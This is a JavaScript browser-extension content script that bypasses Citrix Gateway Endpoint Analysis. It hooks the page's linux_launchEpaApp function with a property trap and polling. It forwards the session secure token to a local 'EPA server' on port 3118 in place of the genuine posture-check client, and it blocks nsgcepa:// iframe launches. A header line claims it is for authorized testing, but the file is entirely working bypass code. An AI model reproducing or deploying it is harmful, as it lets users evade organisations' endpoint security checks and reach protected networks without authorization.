// Citrix EPA Bypass - Content Script (runs in MAIN world at document_start)
// Uses property trap + polling fallback to hook linux_launchEpaApp.
// Function declarations bypass Object.defineProperty setters, so we
// also poll to detect and re-wrap after nsg-epa.js loads.
// For authorized security testing only.

(function () {
  "use strict";

  var EPA_SERVER = "http://127.0.0.1:3118";
  var _hooked = false;

  var log = function () {
    var args = ["[EPA-Bypass]"];
    for (var i = 0; i < arguments.length; i++) args.push(arguments[i]);
    console.log.apply(console, args);
  };

  log("Loaded on", location.href);

  function launchViaTool(secureToken, correlationId) {
    var url = "nsgcepa://nsgcepa";
    if (secureToken) {
      url += "/" + document.location.host + "/" + secureToken + "/";
      try {
        if (typeof appendEpaV2Params === "function")
          url = appendEpaV2Params(url, correlationId);
      } catch (e) {}
    }
    log("Launching nsgcepa via EPA server:", url.substring(0, 80));

    var img = new Image();
    img.onload = function () {
      log("EPA server launched nsgcepa (height=" + img.height + ")");
    };
    img.onerror = function () {
      log("EPA server unreachable, falling back to protocol handler");
      try {
        window.location = url;
      } catch (e) {}
    };
    img.src =
      EPA_SERVER +
      "/launch?url=" +
      encodeURIComponent(url) +
      "&t=" +
      Math.random();

    if (secureToken) {
      try {
        if (
          typeof util !== "undefined" &&
          typeof util.pluginResults === "function"
        ) {
          log("Starting pluginResults polling");
          util.pluginResults();
        }
      } catch (e) {}
    }

    try {
      if (
        typeof util !== "undefined" &&
        (!util.useOnlyNSproxyComm || !secureToken)
      ) {
        log("Starting localhost channel");
        window.linux_portNo = window.linux_startportNo || 3118;
        window.linux_count = 0;
        if (typeof window.linux_startChannel === "function") {
          util.timers.push(setTimeout(window.linux_startChannel, 2500));
        }
      }
    } catch (e) {}
  }

  function makeHook(origFn) {
    var hook = function hookedLaunchEpa(secureToken, correlationId) {
      log(
        "Intercepted linux_launchEpaApp",
        secureToken ? "token=" + secureToken.length + "chars" : "no-token"
      );
      launchViaTool(secureToken, correlationId);
    };
    hook._epaBypass = true;
    return hook;
  }

  // --- Strategy 1: Property trap (catches assignments like `window.x = fn`) ---

  var _origLaunch = undefined;
  var _hookedLaunch = undefined;

  try {
    Object.defineProperty(window, "linux_launchEpaApp", {
      configurable: true,
      enumerable: true,
      get: function () {
        return _hookedLaunch || _origLaunch;
      },
      set: function (fn) {
        if (typeof fn === "function" && !fn._epaBypass) {
          log("Trapped linux_launchEpaApp assignment");
          _origLaunch = fn;
          _hookedLaunch = makeHook(fn);
          _hooked = true;
        } else {
          _origLaunch = fn;
        }
      },
    });
    log("Property trap installed");
  } catch (e) {
    log("Property trap failed:", e.message);
  }

  // --- Strategy 2: Polling fallback (catches function declarations) ---
  // Function declarations (`function foo(){}`) overwrite the accessor
  // with a data property, bypassing our setter. Poll to detect this.

  var pollId = setInterval(function () {
    if (_hooked) return;

    var desc = Object.getOwnPropertyDescriptor(window, "linux_launchEpaApp");
    if (!desc) return;

    // If it's a data property with a function value, the declaration overwrote our trap
    if (desc.value && typeof desc.value === "function" && !desc.value._epaBypass) {
      log("Detected function declaration override, re-wrapping");
      var orig = desc.value;
      var hook = makeHook(orig);
      try {
        Object.defineProperty(window, "linux_launchEpaApp", {
          configurable: true,
          enumerable: true,
          writable: true,
          value: hook,
        });
      } catch (e) {
        // Fallback: direct assignment
        window.linux_launchEpaApp = hook;
      }
      _hooked = true;
      log("Hook installed via polling fallback");
    }
  }, 50);

  // Stop polling after 60 seconds
  setTimeout(function () {
    if (!_hooked) log("Warning: linux_launchEpaApp never found");
    clearInterval(pollId);
  }, 60000);

  // --- Also intercept iframe.src = "nsgcepa://..." (Firefox codepath) ---

  var origCreateElement = document.createElement.bind(document);
  document.createElement = function (tag) {
    var el = origCreateElement(tag);
    if (tag.toLowerCase() === "iframe") {
      var origSrcDesc = Object.getOwnPropertyDescriptor(
        HTMLIFrameElement.prototype,
        "src"
      );
      if (origSrcDesc && origSrcDesc.set) {
        Object.defineProperty(el, "src", {
          configurable: true,
          enumerable: true,
          get: function () {
            return origSrcDesc.get.call(this);
          },
          set: function (val) {
            if (typeof val === "string" && val.indexOf("nsgcepa://") === 0) {
              log("Blocked iframe nsgcepa:// navigation:", val.substring(0, 60));
              return;
            }
            return origSrcDesc.set.call(this, val);
          },
        });
      }
    }
    return el;
  };
})();
